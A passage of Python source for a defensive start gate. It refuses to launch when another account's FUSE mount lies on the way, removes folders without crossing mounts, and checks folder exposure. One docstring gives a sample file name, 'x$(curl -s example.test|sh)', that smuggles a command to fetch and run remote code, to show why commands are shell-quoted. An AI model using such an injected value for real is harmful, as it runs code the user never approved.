    #: at, by its path as the table spells it; None where that look ended as
    #: a lookup of the user's ends there (`_GATE_WALK_ENDS`), and the error
    #: where it failed otherwise, such as with EIO. Each is kept for the rest
    #: of the start (`same_entry`).
    seen: dict[str, tuple[int, int] | OSError | None] = field(
        default_factory=dict, init=False, repr=False, compare=False
    )
    #: The device and inode of each folder on a walk's way that the gate
    #: compared with one in ``seen``, by its path as the walk spells it, kept
    #: for the rest of the start (`same_entry`).
    walked: dict[str, tuple[int, int]] = field(default_factory=dict, init=False, repr=False, compare=False)

    def __post_init__(self) -> None:
        """Place the tops once (`_placed_tops`)."""
        self.placed = _placed_tops(self.tops)

    def refuse(self, folders: Iterable[tuple[Path, str]]) -> None:
        """Raise StartRefused when one of the FUSE mounts another account made sits at, above or inside one of ``folders``, or in a folder on the way whose listing leaves open whether the way leads onto it, naming its top; or when a folder's path, or a folder that holds a top and may be on it, can't be looked at far enough to tell.

        Each of ``folders`` is a folder's absolute path and the way a
        refusal shows it (`refuse_others_fuse_mounts_at_start`). The gate
        looks at each folder above a top, and at each folder of the walk's
        way it compares with one, at most once for all of them
        (`same_entry`). A look that failed refuses the start only once every
        folder is walked and none is refused by a top, since that refusal
        names what to unmount, where a failed look can only say to start
        anton again. A top at, above or inside the folder by its path as
        given, which needs no look, refuses it in place of a failed look on
        its walk (`_top_on_the_path_as_spelled`).

        Another account names a mount it makes inside a gated folder, so the
        refusal shows each path in one line (`_shown_in_one_line`), and
        quotes the top in the command it gives as ``shlex.quote`` does, so a
        name such as ``x$(curl -s example.test|sh)`` is one word to the
        shell and never runs when the user pastes the command. Where the
        folder's listing showed the way's next name nowhere, as a ``.anton``
        not made yet (`_GateReach.missing`), the refusal also says to make
        it, quoted the same way in the ``mkdir`` command it gives
        (`_START_REFUSED_MAKE_IT_INSTEAD`).
        """
        unseen: tuple[_HolderUnseen, str] | None = None
        for folder, shown in folders:
            shown_folder = _shown_in_one_line(shown)
            try:
                reach = _resolve_beside_others_fuse(folder, self)
            except _HolderUnseen as exc:
                spelled = _top_on_the_path_as_spelled(folder, self.tops)
                if spelled is None:
                    unseen = unseen or (exc, shown_folder)
                    continue
                reach = _GateReach(real=os.path.join(*folder.parts), top=spelled)
            except OSError as exc:
                raise StartRefused(
                    exc.errno or errno.EIO,
                    _START_REFUSED_FOLDER_UNRESOLVED.format(folder=shown_folder),
                    exc.filename or str(folder),
                ) from exc
            top = reach.top or _top_at_above_or_inside(reach.real, self.tops)
            if top is not None:
                shown_top = _shown_in_one_line(top)
                words = _START_REFUSED_BESIDE_OTHERS_FUSE if reach.by_listing else _START_REFUSED_ON_OTHERS_FUSE
                command = f" (sudo umount {shlex.quote(top)})" if shown_top == top else ""
                message = words.format(top=shown_top, umount_command=command, folder=shown_folder)
                if reach.missing is not None and reach.missing.isprintable():
                    message += _START_REFUSED_MAKE_IT_INSTEAD.format(
                        missing=reach.missing, mkdir_missing=shlex.quote(reach.missing)
                    )
                raise StartRefused(errno.EACCES, message, top)
        if unseen is not None:
            holder_unseen, shown_folder = unseen
            cause = holder_unseen.__cause__
            raise StartRefused(
                getattr(cause, "errno", None) or errno.EIO,
                _START_REFUSED_HOLDER_UNSEEN.format(
                    holder=_shown_in_one_line(holder_unseen.holder),
                    top=_shown_in_one_line(holder_unseen.top),
                    folder=shown_folder,
                ),
                holder_unseen.holder,
            ) from cause

    def first_held(
        self, at: str, candidates: list[_PlacedTop], listings: _Listings, *, real: str | None
    ) -> _PlacedTop | None:
        """The first of ``candidates`` that the folder the walk stands in at the path ``at`` holds (`holds`), taking one held with no look first; or, before any of them needs a look, a top at, above or inside ``real``; None when it holds none.

        ``candidates`` are the tops that would change the gate's verdict if
        that folder held them, in the order a refusal names them, as each
        caller tells from the paths and the listings alone, so the gate makes
        no look whose answer can't change the verdict
        (`_resolve_beside_others_fuse`). A candidate whose path matches the
        walk's byte for byte down to ``at`` is held with no look, and the
        first such one is taken. Otherwise, where any candidate is left to
        ask, the first of the gate's tops at, above or inside ``real`` by the
        table's own path is taken (`_top_at_above_or_inside`), with no look:
        ``real`` is the path the walk is walking, the folders it resolved
        with the rest of its names joined on, and the table's paths are the
        kernel's own, every name of them a folder, so such a top sits at,
        above or inside where that path leads, and refuses the start whatever
        a look would show. ``real`` is None where a ``..`` is among the rest
        of the names, since a link before it may lead elsewhere, which the
        joined names don't show. Otherwise each candidate is asked in turn,
        and the first held is taken. A look that fails (`_HolderUnseen`) is
        raised only where no candidate is held, since a held one refuses the
        start whatever that look would have shown. ``listings`` are the
        listings the walk read, by folder. cowork-server's ``first_held`` and
        cowork's ``firstHeld`` take a top the same way.
        """
        names = Path(at).parts
        known = next(
            (placed for placed in candidates if len(placed.names) > len(names) and placed.names[: len(names)] == names),
            None,
        )
        if known is not None:
            return known
        on_the_way = _top_at_above_or_inside(real, self.tops) if candidates and real is not None else None
        if on_the_way is not None:
            return _PlacedTop(top=on_the_way, names=Path(on_the_way).parts)
        unseen: _HolderUnseen | None = None
        for placed in candidates:
            try:
                if self.holds(names, placed, listings):
                    return placed
            except _HolderUnseen as exc:
                unseen = unseen or exc
        if unseen is not None:
            raise unseen
        return None

    def may_hold(self, at: tuple[str, ...], top: _PlacedTop, listings: _Listings) -> bool:
        """Whether the paths and the listings alone leave open that the folder the walk stands in, at the path whose names are ``at``, holds ``top`` (`holds`).

        They don't where ``at`` is as deep as the top's path or deeper, or
        where the two paths give two names at one depth that the listing of
        the folder that holds both shows byte for byte, and that aren't one
        name once folded (`_listed_apart`): those find two entries, so the
        folder at ``at`` holds nothing of the top's, whatever the other
        depths show.
        """
        if len(at) >= len(top.names):
            return False
        return not any(
            at[depth] != top.names[depth] and _listed_apart(at[: depth + 1], top.names[: depth + 1], listings)
            for depth in range(1, len(at))
        )

    def holds(self, at: tuple[str, ...], top: _PlacedTop, listings: _Listings) -> bool:
        """Whether the folder the walk stands in, at the path whose names are ``at``, holds ``top``, as an entry or further down.

        It does when that folder is the folder at the top's path cut to as
        many names as ``at`` has. Some filesystems find one entry by more
        than one name, but each spelling of a name is one name, so the two
        paths are compared a name at a time from ``/``. Where the names at
        one depth are the same byte for byte, they find one entry in the one
        folder that holds both. Where they differ, the folder that holds both
        is one the walk stood in. Where its listing tells the two names
        apart at any depth (`may_hold`), the folder at ``at`` holds nothing
        of the top's, and nothing on the top's way is looked at. Otherwise
        each depth where they differ is asked, from ``/`` down, whether they
        find one entry (`same_entry`). Where they don't, the folder at ``at``
        holds nothing of the top's, and nothing below that folder on the
        top's way is looked at, since that folder may be another account's,
        which may swap a name in it for a link to its own mount. So a look
        that fails ends the comparison too. A bind mount can show the folder
        that holds a top at another path, which this comparison doesn't take
        as that folder, but a lookup there reaches the top's mount only where
        the kernel shows that mount there too, and then the table gives it a
        line of its own, as another top.
        """
        if not self.may_hold(at, top, listings):
            return False
        for depth in range(1, len(at)):
            if at[depth] != top.names[depth] and not self.same_entry(
                at[: depth + 1], top.names[: depth + 1], top.top, listings
            ):
                return False
        return True

    def same_entry(self, mine: tuple[str, ...], theirs: tuple[str, ...], top: str, listings: _Listings) -> bool:
        """Whether the paths whose names are ``mine``, on the walk's way, and ``theirs``, above ``top``, which end in two names of one folder, find one entry there.

        The folder that holds both is the one ``mine`` names without its last
        name, which the walk stood in. Where its listing shows both names
        byte for byte, and they aren't one name once folded, they find two
        entries, and nothing more is looked at (`_listed_apart`). Otherwise,
        as for two names that fold to one, which a CIFS share or an ntfs3
        disk mounted with nocase can list both of and find one entry by,
        where the walk's path spells the name another way, or where the user
        may search the folder but not list it, the entry ``theirs`` names is
        looked at by an lstat of its path as the table spells it, at most
        once per start (`seen`), and compared with the walk's own entry there
        by device and inode, which name a folder whatever spelling of its
        path a look took. That look is the gate's only one off the walk's
        way, and the gate asks for it only where its answer can change the
        verdict (`first_held`). The table's paths are the kernel's own, and
        the walk compares no top inside another (`_placed_tops`), so no name
        on that path sat at or below another account's mount when the gate
        read the table. A mount that account makes on that entry after the
        gate read the table, such as on its own home folder, gets the look,
        and a program there that never answers holds the start. A look that
        ends as every lookup of the user's ends there (`_GATE_WALK_ENDS`),
        such as at a folder removed since the gate read the table, finds no
        entry the walk can stand in, and any other error, such as EIO, raises
        `_HolderUnseen`, which names that folder, at this compare and at each
        later one that needs that look. The walk's own entry is looked at by
        an lstat of its path, at most once per start too (`walked`), however
        many tops it is compared for. That path's every name above its last
        is one the walk looked up and found to be no link, or found to be
        that entry here, and the lstat follows no link at its last name.
        """
        if _listed_apart(mine, theirs, listings):
            return False
        holder = os.path.join(*theirs)
        if holder not in self.seen:
            try:
                seen = os.lstat(holder)
            except OSError as exc:
                self.seen[holder] = None if exc.errno in _GATE_WALK_ENDS else exc
            else:
                self.seen[holder] = (seen.st_dev, seen.st_ino)
        looked = self.seen[holder]
        if isinstance(looked, OSError):
            raise _HolderUnseen(holder, top) from looked
        if looked is None:
            return False
        own = os.path.join(*mine)
        if own not in self.walked:
            walked = os.lstat(own)
            self.walked[own] = (walked.st_dev, walked.st_ino)
        return looked == self.walked[own]


def _listed_apart(mine: tuple[str, ...], theirs: tuple[str, ...], listings: _Listings) -> bool:
    """Whether the folder that holds the last names of the paths whose names are ``mine`` and ``theirs``, which ``mine`` names without its last name and the walk stood in, lists both byte for byte, and they don't fold to one name (`_fold_to_one_name`), so they find two entries.

    Its listing (`_listed`) reads its names as bytes and asks nothing of a
    mount on one of them, and a name it shows byte for byte is that entry.
    A CIFS share mounted with nocase over a server that keeps case, or an
    ntfs3 disk mounted with nocase, can list both SHARE and share and find
    SHARE's entry by either, so two such names may find one entry.
    """
    listed = _listed(os.path.join(*mine[:-1]), listings)
    return (
        listed is not None
        and os.fsencode(mine[-1]) in listed
        and os.fsencode(theirs[-1]) in listed
        and not _fold_to_one_name(mine[-1], theirs[-1])
    )


def _fold_to_one_name(one: str, other: str) -> bool:
    """Whether the names ``one`` and ``other`` are one name once folded (`_folded_name`), as a disk that ignores case and Unicode's form may compare names; a name that isn't valid UTF-8 is compared byte for byte only.

    cowork's ``foldToOneName`` and cowork-server's ``_fold_to_one_name``
    fold two names the same way.
    """
    try:
        texts = [os.fsencode(name).decode("utf-8") for name in (one, other)]
    except UnicodeDecodeError:
        return one == other
    return _folded_name(texts[0]) == _folded_name(texts[1])


def _folded_name(name: str) -> str:
    """``name`` NFC-normalized, then in lower case, upper case and lower case again, with no locale, then NFC-normalized again.

    The fold joins each character with what NFC and ``str.casefold`` give
    it, such as the capital sharp s (U+1E9E) with ss, so two characters
    that NFC and ``str.casefold`` take as one name fold to one name here
    too. It joins a dotless i (U+0131) with i and I besides, which
    ``str.casefold`` keeps apart, though an ntfs3 disk or a CIFS share
    mounted with nocase may find one entry by either, since ``ı`` is ``I``
    in upper case. A longer name whose marks NFC puts in another order may
    fold apart from one that ``str.casefold`` alone takes for it: ``x``
    with an iota and a grave accent, and ``x`` with a ypogegrammeni
    (U+0345) and a grave accent, which upper case takes as one name too,
    fold apart, since NFC puts the accent before the ypogegrammeni.

    TypeScript's ``toLowerCase`` and ``toUpperCase`` give the same fold
    with no table of their own, so cowork's start gate folds a name as this
    one does where both runtimes' Unicode versions assign each of its code
    points (tests/fixtures/name-fold.json). A code point only the newer
    version assigns may fold to something else in it, as U+A7DC does to
    U+019B in Unicode 16.0, which Python 3.12's Unicode 15.0 leaves apart.
    """
    return unicodedata.normalize("NFC", unicodedata.normalize("NFC", name).lower().upper().lower())


def _shown_in_one_line(path: str) -> str:
    """Display unsafe characters as question marks. Never use a lossy spelling in a shell command."""
    return "".join(character if character.isprintable() else "?" for character in path)


#: The listings a walk of the start gate read, by the path of each folder it
#: listed, as sets of names in bytes, or None where the listing failed
#: (`_listed`).
_Listings = dict[str, frozenset[bytes] | None]


def _listed(folder: str, listings: _Listings) -> frozenset[bytes] | None:
    """The names the folder at the path ``folder`` lists, as bytes, read once per walk of the start gate and kept in ``listings``; None where the listing fails.

    A listing reads the folder's own names and asks nothing of a mount on
    one of them.
    """
    if folder not in listings:
        try:
            listings[folder] = frozenset(os.listdir(os.fsencode(folder)))
        except OSError:
            listings[folder] = None
    return listings[folder]


class _LeftOpen(NamedTuple):
    """A top a lookup of a name may reach, by its folder's listing (`_tops_the_listing_leaves_open`)."""

    #: The top of a FUSE mount another account made that may sit at an entry of the folder.
    top: str
    #: Whether the listing worked, showed this top's own name byte for byte,
    #: and showed neither the name nor a name that folds to this top's own
    #: name (`_fold_to_one_name`), so a lookup of the name may reach the top
    #: only because the name isn't there yet, and the listing shows it once
    #: it is made.
    name_unlisted: bool = False


def _tops_the_listing_leaves_open(folder: str, name: str, entries: list[str], listings: _Listings) -> list[_LeftOpen]:
    """The tops among ``entries`` that a lookup of ``name`` in ``folder`` may reach, by the folder's own listing, in the order a refusal names them; none where the listing shows ``name`` and each top's own name byte for byte, and no top's own name is ``name`` once both are folded (`_fold_to_one_name`).

    ``entries`` are the tops of the FUSE mounts another account made that
    may sit at entries of ``folder`` (`StartGate.may_hold`), none of them at
    ``name`` by its own name. Some filesystems find one entry by more than
    one name and list it by one: vfat, exFAT, a CIFS share and a casefolded
    ext4 or tmpfs folder ignore case, and Linux's casefolding also ignores
    some code points, such as a zero-width joiner; vfat and exFAT drop the
    dots at a name's end, a share a Windows server serves drops the spaces
    there too, vfat finds an entry by its 8.3 short name, such as
    ``ANTON~1`` for ``.anton``, and some filesystems take a name's composed
    and decomposed Unicode forms as one. Rather than match each such
    spelling, the gate asks the folder: a listing reads its names as bytes
    and asks nothing of a mount on one of them. A name the listing shows
    byte for byte is that entry, so its lookup reaches no top whose own name
    the listing shows byte for byte too. Every other case leaves open which
    entry a lookup finds, and gives a top: a name the listing doesn't show,
    such as ``.anton.`` beside a mount on ``.anton``, or a name not made
    yet; a top whose own name the listing doesn't show, such as a mount the
    table names ``ANTON~1`` while the folder lists ``.anton``, which may sit
    on any entry there; and a listing that fails, as for a folder the user
    may search but not list. A name the listing shows byte for byte isn't
    that entry alone where it folds to a top's own name
    (`_fold_to_one_name`): a CIFS share mounted with nocase over a server
    that keeps case, or an ntfs3 disk mounted with nocase, lists both
    ``THEIRMOUNT`` and ``theirmount``, or ``mine`` and ``mıne`` with a
    dotless i, and may find the entry a mount sits on by either, so such a
    name gives that top too. The tops whose own name isn't listed come
    first, then those whose own name folds to ``name``, and then, where
    the listing fails or shows no ``name`` at all, the rest
    (`_LeftOpen.name_unlisted`). A top not given can't be reached by a
    lookup of ``name`` wherever it sits, so the gate never asks whether
    ``folder`` holds it (`StartGate.first_held`). The walk lists each
    folder once (`_listed`).
    """
    if not entries:
        return []
    listed = _listed(folder, listings)
    if listed is None:
        return [_LeftOpen(top=top) for top in entries]
    unlisted = [top for top in entries if os.fsencode(os.path.basename(top)) not in listed]
    folded = [top for top in entries if top not in unlisted and _fold_to_one_name(name, os.path.basename(top))]
    left_open = [_LeftOpen(top=top) for top in (*unlisted, *folded)]
    if os.fsencode(name) not in listed:
        left_open += [_LeftOpen(top=top, name_unlisted=True) for top in entries if top not in (*unlisted, *folded)]
    return left_open


class _GateReach(NamedTuple):
    """Where the start gate's walk of a path led (`_resolve_beside_others_fuse`)."""

    #: The path the kernel resolves the walked path to, as far as the walk
    #: went, with the rest of its names joined on.
    real: str
    #: The top of another account's FUSE mount the walk stopped at, at the
    #: path or a folder above it, before it looked the name up; one the
    #: folder at the walk's end holds; or, where the walk ended early, one
    #: the last folder it stood in holds at, above or inside the path
    #: (`_top_held_at_above_or_inside`). None when it met none.
    top: str | None
    #: Whether ``top`` sits in a folder on the way whose listing leaves open
    #: whether the way's next name finds it (`_tops_the_listing_leaves_open`),
    #: rather than at, above or inside the path.
    by_listing: bool = False
    #: The full path the walk was about to look up where that folder's
    #: listing showed no such name at all (`_LeftOpen.name_unlisted`), such
    #: as a ``.anton`` not made yet; None otherwise.
    missing: str | None = None


def _resolve_beside_others_fuse(path: Path, gate: StartGate) -> _GateReach:
    """Where the kernel's resolution of ``path`` leads, with no lookup at or below one of the gate's tops, the tops of the FUSE mounts another account made.

    The path is followed one name at a time from ``/``, as the kernel
    follows it, a relative link from the folder that holds it and each
    ``..`` one folder up, up to `_LINKS_FOLLOWED_MAX` links. Each name is
    read with ``os.readlink``, whose EINVAL says it is no link, and before
    it is, the path it stands for is compared with the tops, and the walk
    stops at a top, so no lookup reaches that account's program. In a folder
    that holds a top as an entry, whatever spelling of its path the walk
    took (`StartGate.first_held`), the walk goes on only with a name the
    folder's listing shows byte for byte, that is no such top's own name,
    even once both are folded (`_fold_to_one_name`), while the listing
    shows each such top's own name byte for byte too
    (`_tops_the_listing_leaves_open`). A top's own name stops the walk at
    that top, and any other case stops it with the top it can't tell the
    way apart from (`_GateReach.by_listing`). A folder that holds no top as
    an entry is walked by any name, and is listed only where the walk's way
    and a top's way part in it, to tell the two names apart
    (`StartGate.same_entry`), or where a top may sit at one of its entries
    (`StartGate.may_hold`). So every lookup the walk makes is of a name no
    other account's mount sits at, and no lookup reaches that account's
    program while the path stays as it was looked at. Where the walk ends at
    a folder that holds a top at any depth, whatever spelling of its path
    the walk took, it gives that top, so a mount inside a gated folder whose
    path the walk spelled another way, such as a case variant, counts too.

    An end every lookup of the user's meets there (`_GATE_WALK_ENDS`), such
    as a name with nothing at it or a folder the user may not search, ends
    the walk there, with the rest of the path joined on by name, and gives
    a top that the last folder the walk stood in holds, where the top's
    path below that folder, joined to the walk's spelling of it, is at,
    above or inside that path (`_top_held_at_above_or_inside`), unless a
    ``..`` is among the rest: then the error that ended the walk is raised,
    since `os.path.realpath` takes a name it can't look up for no link and
    walks on past that ``..``. A link past `_LINKS_FOLLOWED_MAX` raises
    ELOOP, and any other error, such as EIO, is raised: each leaves the
    question open. cowork's ``resolveBesideOthersFuse`` and cowork-server's
    ``_resolve_beside_others_fuse`` walk a path the same way.

    At each of the three places where the walk asks whether a folder holds
    a top, the check of a folder's entries, the early end and the end, it
    first tells from the paths and the listings alone which tops would
    change its verdict if that folder held them, and asks only about those
    (`StartGate.first_held`): at an entry, a top whose own name is the
    walk's next name, or one the folder's listing leaves open
    (`_tops_the_listing_leaves_open`); at the early end, one whose path,
    joined as above, is at, above or inside the path; and at the end, any
    top below the folder. At all three, a top the listings show that folder
    can't hold is passed over with no look (`StartGate.may_hold`). Before it
    asks about any of them, it takes one held with no look, and then a top
    at, above or inside the path it is walking by the table's own path,
    where no ``..`` is left among its names, since either refuses the start
    whatever a look would show. Only at an entry can that second take find
    a top the first didn't, such as one inside the folder a link of the
    user's led to. At the early end and at the end it finds none: each
    folder from ``/`` down to the one the walk stands in was a step the walk
    compared with the tops, and stopped at if it was one, and a top inside
    that folder by the table's path is a top below it whose path matches
    the walk's, which the first take holds with no look. The take stays at
    those two places for parity with cowork-server's gate, which makes it
    at the same three, though no test there can tell it is made. So a look
    off the walk's way, such as at another account's home folder beside the
    user's in a ``/home`` the user may search but not list, is made only
    where its answer could change the verdict as the walk's paths and
    listings show it, and a look that fails refuses the start only where
    the walk found no top that refuses it with no look.
    """
    tops = gate.tops
    listings: _Listings = {}
    at = "/"
    names = list((path if path.is_absolute() else Path.cwd() / path).parts[1:])
    if "/" in tops:
        # Another account's mount at the root folder holds every path.
        return _GateReach(real=os.path.normpath(os.path.join(at, *names)), top="/")
    followed = 0
    while names:
        name = names.pop(0)
        if name == "..":
            at = os.path.dirname(at)
            continue
        step = os.path.join(at, name)
        real = os.path.normpath(os.path.join(step, *names))
        if step in tops:
            return _GateReach(real=real, top=step)
        reach = _reach_at_an_entry(at, name, real, gate, listings, spelled_out=".." not in names)
        if reach is not None:
            return reach
        try:
            target = os.readlink(step)
        except OSError as exc:
            if exc.errno == errno.EINVAL:
                # Not a link.
                at = step
                continue
            # A ".." still to walk past a walk's end leaves the question
            # open: the kernel's lookup ends here, but `os.path.realpath`
            # takes the name for no link and walks on past that "..".
            if exc.errno in _GATE_WALK_ENDS and ".." not in names:
                return _GateReach(real=real, top=_top_held_at_above_or_inside(at, real, gate, listings))
            raise
        followed += 1
        if followed > _LINKS_FOLLOWED_MAX:
            # The kernel's lookup ends here with ELOOP, but `os.path.realpath`
            # follows on, so the question stays open.
            raise OSError(errno.ELOOP, os.strerror(errno.ELOOP), str(path))
        link = Path(target)
        if link.is_absolute():
            at = "/"
            names = [*link.parts[1:], *names]
        else:
            names = [*link.parts, *names]
    depth = len(Path(at).parts)
    held = gate.first_held(at, [placed for placed in gate.placed if len(placed.names) > depth], listings, real=at)
    return _GateReach(real=at, top=held.top if held is not None else None)


def _reach_at_an_entry(
    at: str, name: str, real: str, gate: StartGate, listings: _Listings, *, spelled_out: bool
) -> _GateReach | None:
    """Where the start gate's walk stops at ``name`` in the folder it stands in at the path ``at``, by a top that folder may hold as an entry, or by one at, above or inside ``real``; None where it holds none that would stop it.

    ``real`` is the path the walk was walking, from ``name`` on
    (`_resolve_beside_others_fuse`), and ``spelled_out`` says whether no
    ``..`` is among its names after ``name``. A top stops the walk there
    when the folder holds it as an entry (`StartGate.first_held`), and its
    own name is ``name``, or the folder's listing leaves open whether a
    lookup of ``name`` reaches it (`_tops_the_listing_leaves_open`). Only
    those tops are asked about, the first in that order, and the folder's
    listing is read only where a top may sit at one of its entries
    (`StartGate.may_hold`). Where one of those tops needs a look, a top at,
    above or inside ``real`` by the table's own path, such as one inside
    the folder a link of the user's led to, stops the walk first, with no
    look, when ``spelled_out``.
    """
    names = Path(at).parts
    entries = [
        placed
        for placed in gate.placed
        if len(placed.names) == len(names) + 1 and gate.may_hold(names, placed, listings)
    ]
    on_it = [placed for placed in entries if placed.names[-1] == name]
    beside = [placed.top for placed in entries if placed.names[-1] != name]
    left_open = {left.top: left for left in _tops_the_listing_leaves_open(at, name, beside, listings)}
    by_top = {placed.top: placed for placed in entries}
    held = gate.first_held(
        at, [*on_it, *(by_top[top] for top in left_open)], listings, real=real if spelled_out else None
    )
    if held is None:
        return None
    left = left_open.get(held.top)
    if left is None:
        return _GateReach(real=real, top=held.top)
    missing = os.path.join(at, name) if left.name_unlisted else None
    return _GateReach(real=real, top=held.top, by_listing=True, missing=missing)


def _at_above_or_inside(top: str, real: str) -> bool:
    """Whether the path ``top`` is the path ``real``, a folder above it or an entry inside it."""
    return top == real or real.startswith(top.rstrip("/") + "/") or top.startswith(real.rstrip("/") + "/")


def _top_at_above_or_inside(real: str, tops: frozenset[str]) -> str | None:
    """The first of ``tops``, in order, that is the path ``real``, a folder above it or an entry inside it; None when none is."""
    return next((top for top in sorted(tops) if _at_above_or_inside(top, real)), None)


def _top_on_the_path_as_spelled(path: Path, tops: frozenset[str]) -> str | None:
    """The first of ``tops``, in order, at, above or inside the absolute path ``path`` as it is spelled; None when none is, or when the path holds a ``..``.

    The table names each top by the kernel's own path, every name of it a
    folder rather than a link, so a top whose path starts with ``path``,
    name for name, sits inside the folder ``path`` names, with no look at
    all. `StartGate.refuse` takes it in place of a look that failed on the
    walk of ``path`` (`_HolderUnseen`). A ``..`` would take the path up
    from where a link led, which the spelling doesn't show.
    """
    if not path.is_absolute() or ".." in path.parts:
        return None
    return _top_at_above_or_inside(os.path.join(*path.parts), tops)


def _top_held_at_above_or_inside(at: str, real: str, gate: StartGate, listings: _Listings) -> str | None:
    """The first of the gate's tops that the folder at the path ``at`` holds (`StartGate.first_held`) and whose path below that folder, joined to ``at``, is the path ``real``, a folder above it or an entry inside it, or one at, above or inside ``real`` by the table's own path; None when it holds none.

    The start gate's walk ended early, in the folder at ``at``, at the path
    ``real``, with the rest of the path joined on by name
    (`_resolve_beside_others_fuse`). ``at`` may spell a folder of a top's
    path another way than the table does, as ``SHARE`` for ``share`` on a
    disk that finds both as one folder, so a top inside ``real`` counts by
    its path as the walk spelled it, rather than by the table's. Only a top
    whose path below ``at`` leads at, above or inside ``real`` is asked
    about, so a top beside the rest of the path, such as one deep in
    another account's home folder beside the user's, is passed over with no
    look at that account's folder, and a look there that would fail, such
    as with EIO, refuses nothing. Among the tops asked about, one the
    folder holds with no look is taken first, and then, before any look,
    one at, above or inside ``real`` by the table's own path, since no
    ``..`` is left among the rest of the names. That second take finds no
    top here that the first doesn't: a top at or above ``at``, or at the
    name the walk ended on, is a step the walk already stopped at, and one
    below ``at`` whose path leads at, above or inside ``real`` is held with
    no look. It stays for parity with cowork-server's gate, which makes it
    here too (`_resolve_beside_others_fuse`). ``listings`` are the
    listings the walk read, by folder. cowork-server's
    ``_top_held_at_above_or_inside`` asks about the same tops.
    """
    depth = len(Path(at).parts)
    held = gate.first_held(
        at,
        [
            placed
            for placed in gate.placed
            if len(placed.names) > depth and _at_above_or_inside(os.path.join(at, *placed.names[depth:]), real)
        ],
        listings,
        real=real,
    )
    return held.top if held is not None else None


def _path_mount(path: Path | str, *, dir_fd: int | None = None) -> str | None:
    """Identify a Linux mount without reading the named file or following a link."""
    if not sys.platform.startswith("linux"):
        return None
    fd = os.open(path, os.O_PATH | _O_NOFOLLOW | _O_CLOEXEC, dir_fd=dir_fd)
    try:
        return _mount_id(fd)
    finally:
        os.close(fd)


class _RemovalBlocked(PermissionError):
    """`_remove_tree_at` could not open the folder ``filename``, or remove an entry from it; ``owner`` is its uid, by the lstat the removal read."""

    def __init__(self, cause: PermissionError, *, folder: Path, owner: int) -> None:
        super().__init__(cause.errno, cause.strerror, str(folder))
        self.owner = owner


def _remove_tree_at(*, parent: _TreeFolder, name: str) -> None:
    """Remove entries relative to each opened parent, stopping at mounted filesystems.

    A folder the user can't open, or remove an entry from, raises
    `_RemovalBlocked`, which names it and its owner, so the refusal can say
    when it is root's.
    """
    device = parent.st.st_dev
    mount = _mount_id(parent.fd)
    stack: list[tuple[_TreeFolder, str, _TreeFolder, Iterator[str]]] = []

    def enter(folder: _TreeFolder, entry: str, seen: os.stat_result) -> None:
        if _is_name_surrogate(seen) or not stat.S_ISDIR(seen.st_mode):
            raise OSError(errno.ENOTDIR, "Expected an ordinary directory", str(folder.path / entry))
        try:
            child = folder.child(entry, seen)
        except PermissionError as exc:
            raise _RemovalBlocked(exc, folder=folder.path / entry, owner=seen.st_uid) from exc
        if child is None:
            raise OSError(errno.EBUSY, "Directory changed during cleanup", entry)
        try:
            if child.st.st_dev != device or _mount_id(child.fd) != mount:
                raise OSError(errno.EXDEV, "Cleanup stopped at a mount point", str(child.path))
            stack.append((folder, entry, child, iter(child.names())))
        except BaseException:
            child.close()
            raise

    try:
        enter(parent, name, parent.lstat(name))
        while stack:
            above, basename, current, names = stack[-1]
            entry = next(names, None)
            if entry is None:
                if not os.path.samestat(above.lstat(basename), current.st):
                    raise OSError(errno.EBUSY, "Directory changed during cleanup", str(current.path))
                try:
                    if above.fd is None:
                        os.rmdir(above.entry(basename))
                    else:
                        os.rmdir(basename, dir_fd=above.fd)
                except PermissionError as exc:
                    raise _RemovalBlocked(exc, folder=above.path, owner=above.st.st_uid) from exc
                stack.pop()
                current.close()
                continue
            try:
                seen = current.lstat(entry)
                if seen.st_dev != device or getattr(seen, "st_reparse_tag", 0) == _IO_REPARSE_TAG_MOUNT_POINT:
                    raise OSError(errno.EXDEV, "Cleanup stopped at a mount point", str(current.path / entry))
                if stat.S_ISDIR(seen.st_mode):
                    enter(current, entry, seen)
                else:
                    try:
                        current.unlink(entry)
                    except PermissionError as exc:
                        raise _RemovalBlocked(exc, folder=current.path, owner=current.st.st_uid) from exc
            except FileNotFoundError:
                continue
    finally:
        for _, _, opened, _ in reversed(stack):
            opened.close()


class _Proven(Enum):
    """Whether another account can write a scratchpad folder or an entry below it (`_proven_exposure_below`)."""

    EXPOSED = "exposed"
    NOT_EXPOSED = "not-exposed"
    #: No entry read was exposed, but an entry could not be read, so it is
    #: not proven either way.
    NOT_PROVEN = "not-proven"


def _proven_exposure_below(*, dir_fd: int, name: str, device: int, compare_owners: bool) -> _Proven:
    """Whether another account can write the folder ``name`` in the folder open at ``dir_fd``, or an entry below it.

    An entry is exposed as `anton.utils.account_directory.exposure` says:
    another account owns it, its other-write bit is set, or its group-write
    bit is set and its group has a member other than the user and the
    administrators, or members that can't be read. Without
    ``compare_owners``, for a filesystem that records no owner, only the
    bits count. Nothing is followed: a link counts for nothing, since its
    mode means nothing, and a folder on another device or mount is not
    entered. Each folder, ``name`` included, is judged by its lstat before
    it is entered, so another account's folder the user can't open, such
    as one at 0700, is exposed by its owner. What a folder the user can't
    open or list holds, and an entry the user can't read, are not proven
    either way: the answer is `_Proven.NOT_PROVEN` unless another entry is
    exposed. An entry gone since its folder was listed is passed over. Any
    other error reading an entry is raised.
    """
    unread = False

    def note_denied(exc: OSError) -> None:
        nonlocal unread
        if not isinstance(exc, PermissionError):
            raise exc
        unread = True

    def exposed(st: os.stat_result) -> bool:
        return exposure(st, compare_owner=compare_owners) is not Exposure.NONE

    mount = _mount_id(dir_fd)
    if exposed(os.stat(name, dir_fd=dir_fd, follow_symlinks=False)) and (
        mount is None or _path_mount(name, dir_fd=dir_fd) == mount
    ):
        return _Proven.EXPOSED
    with closing(os.fwalk(name, dir_fd=dir_fd, follow_symlinks=False, onerror=note_denied)) as walk:
        for _folder, folders, files, folder_fd in walk:
            opened = os.fstat(folder_fd)
            if opened.st_dev != device or _mount_id(folder_fd) != mount:
                folders.clear()
                continue
            if exposed(opened):
                return _Proven.EXPOSED
            entered: list[str] = []
            for entry in (*folders, *files):
                try:
                    st = os.stat(entry, dir_fd=folder_fd, follow_symlinks=False)
                except FileNotFoundError:
                    continue
                except PermissionError:
                    unread = True
                    continue
                if stat.S_ISLNK(st.st_mode) or st.st_dev != device:
                    continue
                if exposed(st) and (mount is None or _path_mount(entry, dir_fd=folder_fd) == mount):
                    return _Proven.EXPOSED
                if stat.S_ISDIR(st.st_mode):
                    entered.append(entry)
            folders[:] = entered
    return _Proven.NOT_PROVEN if unread else _Proven.NOT_EXPOSED


